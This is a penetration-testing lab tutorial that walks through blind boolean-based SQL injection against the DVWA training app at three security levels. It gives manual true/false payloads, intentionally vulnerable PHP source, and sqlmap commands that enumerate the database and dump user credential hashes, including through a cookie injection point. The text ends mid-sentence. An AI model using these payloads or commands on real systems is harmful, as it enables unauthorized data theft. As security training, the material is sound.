### INTRODUCTION

Blind SQL injection is a type of SQL Injection attack that asks the database true or false questions and determines the answer based on the application's response. This is also referred to as Blind Boolean-Based SQL injection as we rely on the true or false responses for exploitation.

This attack is often used when the web application is configured to show generic error messages. When the database does not output data to the web page, an attacker is forced to steal data by asking the database a series of true or false questions. This makes exploiting the SQL Injection vulnerability more difficult, but not impossible.

> |   |   |
> |---|---|
> ||**Key:** The "blind" in Blind SQL Injection means you get no direct data or detailed error messages back from the database. Your only clues are the application's different responses to queries that are logically true or false.|

**Why This Matters:** As a security professional, mastering blind SQL injection is crucial because it is a prevalent vulnerability that bypasses simple error suppression. Unlike classic SQL injection, where the database provides direct feedback, blind techniques require a methodical, inferential approach. Successfully exploiting it demonstrates a sophisticated understanding of database interaction and is a key skill for thorough penetration testing. In this lab, you will use the DVWA (Damn Vulnerable Web Application) and the automation tool **sqlmap** to practice these techniques.

## Lab access

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP/URL**|**Username**|**Password**|
|Kali|192.168.125.100|kali|password|
|WebServer|http://192.168.125.150/|admin|password|

For VPN access steps see the Rules section.

### OBJECTIVE

The objective of this lab is to retrieve the version of the backend SQL database server through a blind SQL Injection attack.

Now that you understand the context, let's begin by examining the application's behavior at the lowest security setting.

### SECTION 1: Low

### UNDERSTANDING YOUR WEB APPLICATION

When identifying web application vulnerabilities the first step we need to take is understanding the basic web application functionality. This involves discovering user input points and understanding the way the application responds to user input.

Since this tutorial uses the DVWA vulnerable web app to showcase this vulnerability, we need to do the following:

1. Log in to the application via the login page - http://192.168.125.150/login.php (you can do this via the provided Kali VM or with your own VM)
    
2. Select the DVWA Security Level to **Low**.
    
3. Switch to the SQL Injection (Blind) page.
    

Now that we are all set, we can start getting the hang of the page functionality.

The web page accepts user input in the User ID form, it seems to require us to submit an integer as IDs are usually numbers. When we provide input **1** the web page returns the message **User ID exists in the database**. The very basic functionality is providing a number to see if the ID exists.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/5f234d77_2022-07-26_13-38.png)

### EXPLOITATION & MEETING OUR OBJECTIVE

Let's review the application's source code to understand what's happening behind the scenes. To do that, simply click on the **"View Source"** button.

```

1) <?php 
2) 
3) if( isset( $_GET[ 'Submit' ] ) ) { 
4)     // Get input 05) $id = $_GET[ 'id' ]; 
5) 
6)     // Check database 
7)     $getid = "SELECT first_name, last_name FROM users WHERE user_id = '$id';"; 
8)     $result = mysqli_query($GLOBALS["___mysqli_ston"], $getid ); // Removed 'or die' to suppress mysql errors 
9) 
10)     // Get results 
11)     $num = @mysqli_num_rows( $result ); // The '@' character suppresses errors 
12)     if( $num > 0 ) { 
13)         // Feedback for end user 
14)         echo '<pre>User ID exists in the database.</pre>'; 
15)     } 
16)     else { 
17)         // User wasn't found, so the page wasn't! 
18)         header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' ); 
19) 
20)         // Feedback for end user 
21)         echo '<pre>User ID is MISSING from the database.</pre>'; 
22)     } 
23) 
24)     ((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ? false : $___mysqli_res); 
25) } 
26) 
27) ?> 
```

The application performs the following:

- **[Line 3-5]** The application checks if the form was submitted and assigns the supplied user input to the **$id** variable.
    
- **[Line 7-9]** It carries out an SQL query that selects the **first_name** and **last_name** columns from the table **users**. Then, the application uses the **WHERE** clause to filter the output. In this case, the database will return only the rows where the **user_id** column matches the value supplied by the user (us). The application then assigns the result of the SQL query to the **$result** variable. It is also important to note that **Line 9** has a comment that states that **Removed 'or die' to suppress MySQL errors**.
    
- **[Line 11-16]** It assigns the number of returned rows to the **$num** variable. It then checks if the number is greater than 0, this means that the SQL query returned some data which indicates that the query returned true. Finally, it returns the generic message **User ID exists in the database**. Again, note that there is a comment that says **The '@' character suppresses errors**.
    
- **[Line 17-23]** If the SQL query did not return any rows, the application returns an HTTP 404 message and displays the output **User ID is MISSING from the database**.
    
- **[Line 25]** The application closes the connection with the backend database.
    

From reviewing the source code, we see there's no validation that restricts us from supplying any other form of input such as strings and special characters. By providing string input such as `test` we get the expected error message: **User ID is MISSING from the database**.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/2dbc1112_2022-07-26_13-45.png)

Let's try to inject the following input that includes a single quote character `admin'` and observe what happens. The application simply returns the message that the provided user id was not found in the database which is expected.

We know that the SQL query carried out by the application is the following:

```
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```

Therefore, when we supplied the input `admin'`, the query became as shown below. If you look closely, you will notice that the SQL syntax is incorrect due to the extra quote. However, the application did not return any SQL errors because the errors are disabled and the application returns a generic message.

```
SELECT first_name, last_name FROM users WHERE user_id = 'admin''';
```

Let's do the following tests to determine if our input changes the structure of the query. We need to submit inputs that do not break the SQL syntax and attempt to force the query to return either true or false (based on our input).

When we submit the input `admin' or '1'='1`, the application returns the message **User ID exists in the database**.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/987e6a8e_useridexists.png)

> |   |   |
> |---|---|
> ||**Key:** This is the core mechanic of a boolean-based attack. The "User ID exists" message is our signal for "TRUE," and "User ID is MISSING" is our signal for "FALSE." By controlling the injected query, we can now ask the database any yes/no question.|

From the above output, we have caused the application to return a **true** response as we know IDs should be numerical and it is HIGHLY unlikely that there is a user who has the ID `admin' or '1'='1`. On the other hand, when we submit the input `admin' or '1'='2`, the application returns the message **User ID is MISSING from the database**, due to the fact, that our input changes the query's structure and causes it to return **false**.

In Blind SQL Injection, we can ask the database true or false questions and determine the answer based on the application's response. For instance, by providing the input `1' order by 5 #`, the application returns the message **User ID is MISSING from the database.** This is because the SQL query returns false! So, in this case, the Blind SQL Injection is boolean-based meaning that we can verify whether certain conditions are true or false. The **ORDER BY** keyword is used to sort the result-set in ascending or descending order by the selected column. When the application returns **FALSE**, it indicates that the original SQL query selects less than 5 columns, but we already knew that since we've seen the source code of the application.

So by submitting the input `1' order by 2 #`, the application returns the message **User ID exists in the database.** which indicates that the query is valid and returned **TRUE**.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/6ff6bead_useridexists2.png)

> |   |   |
> |---|---|
> ||**Reflection Point:** The manual exploitation relied on the application returning two different messages: "User ID exists..." and "User ID is MISSING...". How would your manual approach have to change if the application returned the exact same page content for both a valid and invalid user ID?|

_**Model Answer:** If the page content were identical, a boolean-based approach wouldn't work. I would have to switch to a time-based blind injection. This would involve injecting a command like `AND SLEEP(5)` and measuring the server's response time. A long delay would indicate a "true" condition, while a fast response would mean "false"._

Note the **#** symbol at the end of our input. SQL comments are used to explain sections of SQL statements, or to prevent the execution of SQL statements. Single line comments start with **--** or **#**.

**NOTE:** In MySQL, the `--` comment requires a space after it (e.g., `' -- '`), while the `#` comment does not. Forgetting the space after the double-dash is a common reason for queries to fail.

Any text that follows the aforementioned symbols will not be executed. It is important to know that In MySQL, the **--** (double-dash) comment style requires the second dash to be followed by at least one whitespace or control character (such as a space, tab, newline, and so on).

Now that we know the number of columns, we can start extracting information.

### Enumerate database user

When we supply the input `1' union select 1,user() --` ensuring to include a space at the end, the application returns **User ID exists in the database**.

Remember, this is a Blind SQL Injection, so we need to find a different way of extracting information from the backend database.

In Blind Boolean-Based SQL Injections, we can ask the database a series of true or false questions to extract information. For instance, we can ask the question, is the first character of the server's hostname **a**? If this is true, the application will return the message **User ID exists in the database.**

On the other hand, if it's false, the application will display the message **User ID is MISSING from the database.** and we can move on to the next character.

The following example below uses the **SUBSTRING** sql function which extracts a substring from a string (starting at any position).

For example, **substring("ABCD",1,1)** will return **A**. **substring("ABCD",1,2)** will return **AB**. **substring("ABCD",3,1)** will return **C**. For more information about substring, please refer to [https://dev.mysql.com/doc/refman/8.0/en/string-functions.html#function_substring](https://dev.mysql.com/doc/refman/8.0/en/string-functions.html#function_substring).

With this information, we can extract which user is running the database one character at a time with the below inputs.

```
FIRST CHARACTER: 

Input: 

1' AND SUBSTRING(user(),1,1)='a' -- 

User ID is MISSING from the database. [FALSE]

Input: 

1' AND SUBSTRING(user(),1,1)='b' -- 
   
User ID is MISSING from the database. [FALSE]

... snip ...

Input: 1' AND SUBSTRING(user(),1,1)='r' -- 
    User ID exists in the database. [TRUE]
```

From the above, we go through all the letters in the alphabet until we find one that returns true before moving to the second letter. After some time we discover that the first letter is **r**.

```

SECOND CHARACTER: 

Input: 

1' AND SUBSTRING(user(),1,2)='ra' -- 

User ID is MISSING from the database. [FALSE]

Input: 

1' AND SUBSTRING(user(),1,2)='rb' -- 
    
User ID is MISSING from the database. [FALSE]

... snip ...

Input: 1' AND SUBSTRING(user(),1,2)='ro' -- 
    User ID exists in the database. [TRUE]
```

Using the approach demonstrated above, an attacker can extract information from the database even if it's Blind! However, this approach takes a lot of time to exploit manually! We can either write our own automated script to with logic to perform the above or use publicly available tools to exploit this weakness much faster.

> |   |   |
> |---|---|
> ||**Key:** Tools like `sqlmap` are not magic. They are simply automating the tedious, character-by-character "true/false" process you just learned. Understanding the manual method is key to using the tools effectively and troubleshooting when they fail.|

For this tutorial, we will use **sqlmap** ([https://sqlmap.org](https://sqlmap.org)) which is an open-source penetration testing tool that automates the process of detecting and exploiting SQL injection flaws and taking over database servers. Please note for the scenario, sqlmap is already installed.

**NOTE:** Watch out for this: The most common reason `sqlmap` fails on authenticated pages is an expired or incorrect session cookie. Always copy the latest `PHPSESSID` value from your browser's developer tools or Burp Suite before running a command.

For all commands in this section, you are required to first, login to the DVWA application and copy the session cookie from your browser and replace the PHPSESSID in the command.

To start off with sqlmap we can confirm the presence of the SQL injection vulnerability.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" --batch
```

As we can see from the output, sqlmap successfully identified the vulnerability as Boolean-Based Blind SQL Injection after performing several tests. We also see that time-based blind injection can be achieved but that is not in scope for this scenario.

**NOTE:** Boolean-based (what we are doing) relies on the application's content changing ("exists" vs "missing"). Time-based injection, which `sqlmap` also detected, works by injecting a `SLEEP()` command and measuring how long the server takes to respond. It's used when the application gives the exact same response for both true and false conditions.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/05f92060_2022-07-26_15-01.png)

To retrieve the database **user** used by the application to connect to the backend database server, we can run the below command. Don't forget to change the PHPSESSID to your own session.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" --current-user -p id --batch
```

- **-u** argument takes the target URL.
    
- **--technique** argument accepts the SQL injection technique to be used during the attack. In this case, we know it's boolean (B).
    
- **--cookie** option takes the HTTP to be included in all requests. We want to be authenticated to the DVWA web application so sqlmap can interact with the SQL Injection (Blind) web page.
    
- **--current-user** retrieves the DBMS current user.
    
- **-p** the parameter to test. In this case, we want to exploit the **id** HTTP GET parameter.
    
- **--batch** use default behaviour and don't take any user input during execution.
    

And magic happens! sqlmap managed to identify and exploit the Blind SQL Injection to retrieve the current user of the database which is **root@localhost** as the image below.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/3cd72686_2022-07-26_14-58.png)

> |   |   |
> |---|---|
> ||**Reflection Point:** `sqlmap` automated the process of finding the database user `root@localhost`. Based on the manual `SUBSTRING()` method you saw earlier, what specific series of true/false questions do you think `sqlmap` was asking the database to retrieve that name?|

_**Model Answer:** `sqlmap` was likely performing the same `SUBSTRING()` attack but much faster. It would ask questions like: "Is the first character of `user()` > 'm'?", "Is it > 's'?", "Is it < 's'?", etc., using a binary search to quickly narrow down each character. It would then move to the second character (`SUBSTRING(user(),2,1)`) and repeat the process until the full string `root@localhost` was reconstructed._

Having successfully retrieved the database user, the next logical step is to discover what databases are on the server.

### Enumerate database names

To enumerate the database names, we can use the **--dbs** option as shown below:

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" -p id --dbs
```

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/f56a2c24_sqlmapdatabasenames.png)

There are four databases, however, we are interested in **dvwa**.

### Enumerate table names

The dvwa database looks interesting, so let's enumerate its table names. There are 2 tables: guestbook, and users.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" -p id -D dvwa --tables
```

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/74a58659_sqlmapuserstable.png)

### Enumerate column names of the user's table

Database tables called users usually contain user credentials, so let's retrieve the column names (**--columns** option) of the user's table.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" -p id -D dvwa -T users --columns
```

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/c8abb5fa_columnssqlmapexploit.png)

### Retrieve User Credentials

By running the following sqlmap command, we can retrieve the username and password of the DVWA users. Note that the password of the users is stored in a hash format and not in cleartext. A real attacker would proceed to crack the retrieved hashes and gain unauthorized access to the application, however, password cracking is out of scope for this tutorial.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" -p id -D dvwa -T users -C user,password --dump
```

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/a887a617_sqlmapdumppasswords.png)

Type **n** for no if is asking for cracking the hashes. Cracking is out of scope in this tutorial.

### Meet the Objective

Now that we have an idea of how sqlmap works, let's meet the objective; retrieve the version of the backend SQL database server through a blind SQL Injection attack. To retrieve the database's version, we can use the **-b** option to retrieve the banner as shown below:

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=low; PHPSESSID=qa4g465t8d34hr5kntgu1a5tc0" -p id -b
```

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/9f355cd5_databseversion.png)

The retrieved database version is **5.5.58-0ubuntu0.14.04.1**.

You have successfully exploited the vulnerability on the "Low" security setting. Now, let's increase the difficulty and see how the attack changes.

### SECTION 2: Medium

In this section, we will be using the very same page but only changing the DVWA Security Level to **Medium**.

Since we are already familiar with the application functionality we will jump to exploitation.

### EXPLOITATION

Since we have access to the source code, we can view what is done differently on this Medium security level. Simply click on the **View Source** button.

```

1) <?php 
2) 
3) if( isset( $_POST[ 'Submit' ] ) ) { 
4)     // Get input 
5)     $id = $_POST[ 'id' ]; 
6)     $id = ((isset($GLOBALS["___mysqli_ston"]) && is_object($GLOBALS["___mysqli_ston"])) ? mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $id ) : ((trigger_error("[MySQLConverterToo] Fix the mysql_escape_string() call! This code does not work.", E_USER_ERROR)) ? "" : "")); 
7) 
8)     // Check database 
9)     $getid = "SELECT first_name, last_name FROM users WHERE user_id = $id;"; 
10)     $result = mysqli_query($GLOBALS["___mysqli_ston"], $getid ); // Removed 'or die' to suppress mysql errors 
11) 
12)     // Get results 
13)     $num = @mysqli_num_rows( $result ); // The '@' character suppresses errors 
14)     if( $num > 0 ) { 
15)         // Feedback for end user 
16)         echo '<pre>User ID exists in the database.</pre>'; 
17)     } 
18)     else { 
19)         // Feedback for end user 
20)         echo '<pre>User ID is MISSING from the database.</pre>'; 
21)     } 
22) 
23)    //mysql_close(); 
24) } 
25) 
26) ?> 
```

**NOTE:** Watch out for this: This is a classic security mistake. The code uses `mysqli_real_escape_string` (Line 6) to prevent injection, but then fails to put quotes around the `$id` variable in the query (Line 9). Since the parameter is treated as a number, the escaping function has no effect, and the injection works perfectly. A security control is only effective if it's implemented correctly.

The application performs the following:

- **[Line 3-6]** The application checks if the form was submitted and assigns the supplied user input to the **$id** variable. The application uses the **mysqli_real_escape_string** function, which escapes special characters (adds a backslash before special characters). For instance, if we submit the input **test'**, our input will become **test\'**.
    
- **[Line 8-10]** It executes an SQL query that selects the **first_name** and **last_name** columns from the table users. Then, the application uses the WHERE clause to filter rows that meet certain criteria. In this case, the database will return only the rows where the **user_id** column matches the value supplied by the user (us). The application then assigns the result of the SQL query to the **$result** variable. It is also important to note that **Line 10** has a comment that states that **Removed 'or die' to suppress MySQL errors**.
    
- **[Line 12-17]** It assigns the number of returned rows to the **$num** variable. It then checks if the number is greater than 0, this means that the SQL query returned some data which indicates that the query returned true. Finally, it returns the generic message **User ID exists in the database**. Again, note that there is a comment that says **The '@' character suppresses errors**.
    
- **[Line 18-21]** If the SQL query did not return any rows, the application returns the message **User ID is MISSING from the database**.
    
- **[Line 23]** A commented-out line that was meant to close the connection with the backend database.
    

Since the input is sent via POST request, we need to use BurpSuite to modify the requests. Submit the form and use Burpsuite to intercept the request. Once intercepted, send the request to the repeater tab so we can easily edit and resend requests to our target.

When modify the **id** parameter value to **admin'admin** and send the request, the application simply responds with the message **User ID is MISSING from the database** which is expected.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/13c5ee7e_useridmissing.png)

Similar to the previous section we'll do a quick test to confirm we can get true and false responses by supplying the below input.

`1 AND 1=1 --` - True

`1 AND 1=2 --` - False

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/4e489c78_useridexists3.png)

> |   |   |
> |---|---|
> ||**Reflection Point:** In the Medium level, the `mysqli_real_escape_string` function was used but failed to prevent the injection. Why did the payload `1 AND 1=1` work even though this security function was present?|

_**Model Answer:** The function failed because the developer did not enclose the `$id` variable in the SQL query with single quotes (`'`). The function is designed to escape characters within a string context. Since the query treated the input as a number (`WHERE user_id = $id`), our payload `1 AND 1=1` was interpreted directly by the database as numeric and logical operators, completely bypassing the string-based defense._

We'll continue with our use of sqlmap but this time specifying that this is a POST request.

To retrieve the database user used by the application to connect to the backend database server, we can run the following command. Don't forget to change the **PHPSESSID** to your session, which you can take directly from the burp repeater tab.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=medium; PHPSESSID=2holahb3018kljg7vcjqomsn75" --current-user --data "id=1&Submit=Submit" 
```

The **--data** option specifies the attack to use post requests.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/28db8f75_gotuserinmediumsecurity.png)

Sqlmap managed to identify and exploit the Blind SQL Injection to retrieve the current user of the database, which is **root@localhost.**

Since we know what are the databases and tables we skip these attacks and go directly to the last command to retrieve users' hashes. Remember to modify the session cookie.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --technique=B --cookie "security=medium; PHPSESSID=2holahb3018kljg7vcjqomsn75" --current-user --data "id=1&Submit=Submit" -p id -D dvwa -T users -C user,password --dump
```

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/de0e3806_exploitedmediumsecurity.png)

With the "Medium" level compromised, it's time to tackle the final challenge.

### SECTION 3: High

Similar to Section 2, we will modify the security level to **High.** The application functionality changes a bit. When we click on the provided link, we see a pop up with the input field.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/f75b8317_2022-07-26_15-44.png)

Once we submit the input of 1, we get the response `Cookie ID set!` and the response from the server in the original page that User ID exists.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/a4450353_2022-07-26_15-45.png)

**NOTE:** Watch out for this: The attack surface has changed. The vulnerable input is no longer in the URL (GET) or the request body (POST). It is now in a cookie value. This is a common tactic to hide vulnerabilities from basic scanners, which may not be configured to test cookie parameters.

### EXPLOITATION

Let's review the source code of the application to understand what's happening behind the scenes.

```

1) <?php 
2) 
3) if( isset( $_COOKIE[ 'id' ] ) ) { 
4)     // Get input 
5)     $id = $_COOKIE[ 'id' ]; 
6) 
7)     // Check database 
8)     $getid = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;"; 
9)     $result = mysqli_query($GLOBALS["___mysqli_ston"], $getid ); // Removed 'or die' to suppress mysql errors 
10) 
11)     // Get results 
12)     $num = @mysqli_num_rows( $result ); // The '@' character suppresses errors 
13)     if( $num > 0 ) { 
14)         // Feedback for end user 
15)         echo '<pre>User ID exists in the database.</pre>'; 
16)     } 
17)     else { 
18)         // Might sleep a random amount 
19)         if( rand( 0, 5 ) == 3 ) { 
20)             sleep( rand( 2, 4 ) ); 
21)         } 
22)   
23)         // User wasn't found, so the page wasn't! 
24)         header( $_SERVER[ 'SERVER_PROTOCOL' ] . ' 404 Not Found' ); 
25)
25)         // Feedback for end user 
26)         echo '<pre>User ID is MISSING from the database.</pre>'; 
27)     } 
28) 
29)     ((is_null($___mysqli_res = mysqli_close($GLOBALS["___mysqli_ston"]))) ? false : $___mysqli_res); 
30) } 
31) 
32) ?> 
```

The application performs the following:

- **[Line 3-5]** The application checks if the HTTP request contains a cookie called **id** which has a value different than NULL and assigns the cookie value to the **$id** variable.
    
- **[Line 7-9]** It carries out an SQL query that selects the **first_name** and **last_name** columns from the table users. Then, the application uses the WHERE clause to filter rows that meet certain criteria. In this case, the database will return only the rows where the **user_id** column matches the value supplied by the user (us). Then, the application uses the LIMIT statement to limit the number of records returned based on the provided limit value. In this case, the database will return only one (1) row where the **user_id** column matches our input. Finally, the application assigns the result of the SQL query to the **$result** variable. It is also important to note that **Line 9** has a comment that states that **Removed 'or die' to suppress MySQL errors**.
    
- **[Line 11-16]** It assigns the number of returned rows to the **$num** variable. It then checks if the number is greater than 0, this means that the SQL query returned some data which indicates that the query returned true. Finally, it returns the generic message **User ID exists in the database**. Again, note that there is a comment that says **The '@' character suppresses errors**.
    
- **[Line 17-21]** If the SQL query did not return any rows, the application sleeps (waits) for a few seconds.
    
- **[Line 23-28]** The application then returns an HTTP 404 message and displays the output **User ID is MISSING from the database**.
    
- **[Line 30]** The application closes the connection with the backend database.
    

Additionally, it is important to note that this code is executed when the user visits the initial page (that is `/dvwa/vulnerabilities/sqli_blind/`) and not the popup window.

Based on the application's functionality and behavior, we can safely assume that the functionality of the popup window sets the value we supply to the HTTP cookie called **id**. That's why the application showed the **User ID exists in the database.** when we supply input **1**.

The application set the **id** cookie to **1**. So, when the initial page (that is `/dvwa/vulnerabilities/sqli_blind/`) was automatically refreshed, our query became as shown below:

`$query = "SELECT first_name, last_name FROM users WHERE user_id = '1' LIMIT 1;";`

The same approach that was used in the previous sections when testing true and false responses can also be applied to the cookie parameter. You would need BurpSuite to achieve this comfortably. We will not cover this and leave the exercise to the reader.

Let's use sqlmap to automate the process, since we know the database names, columns and tables let's go directly to sqlmap to dump user information.

```
sqlmap -u "http://192.168.125.150/vulnerabilities/sqli_blind/" --technique=B --cookie "id=1*; security=high; PHPSESSID=2holahb3018kljg7vcjqomsn75" -D dvwa -T users -C user,password --dump
```

> |   |   |
> |---|---|
> ||**Key:** The asterisk (`*`) in `id=1*` is a special marker for `sqlmap`. It explicitly tells the tool, "This is the injection point. Test here." This is essential when the vulnerable parameter isn't obvious or is in a non-standard location like a cookie.|

Please note the **--cookie** option. If you look closely, you will see that the **id** cookie contains an appended asterisk (*).

The asterisk indicates the place that sqlmap should inject its payloads. This is where our injection point is. If it asks for cracking, type **n** for no, because the cracking process is out of scope for this tutorial.

![](https://cdn.cyberranges.com/public/user/62d13a9824b42e00074861b5/4eb417df_exploitedhighsecurity.png)

> |   |   |
> |---|---|
> ||**Reflection Point:** The High security level moved the vulnerable parameter from the URL to a cookie. Besides making the injection point less obvious, what is another significant advantage for an attacker when the vulnerability is in a persistent cookie like this?|

_**Model Answer:** A significant advantage is that the malicious payload can persist across multiple page loads and interactions without needing to be re-injected into the URL each time. Once the cookie is set with the payload, every subsequent request to that page (or even other pages on the site that read that cookie) will trigger the exploit, potentially making the attack more stable and less "noisy" in server logs._

This time we have used SQL injection code in cookie and sqlmap does this automatically.

### CONCLUSION

It is highly recommended to do more reading to ensure that you fully understand the philosophy of blind SQL Injections and go through the options of sqlmap to understand its capabilities.

We have successfully exploited SQL injection blind vulnerability. Go ahead and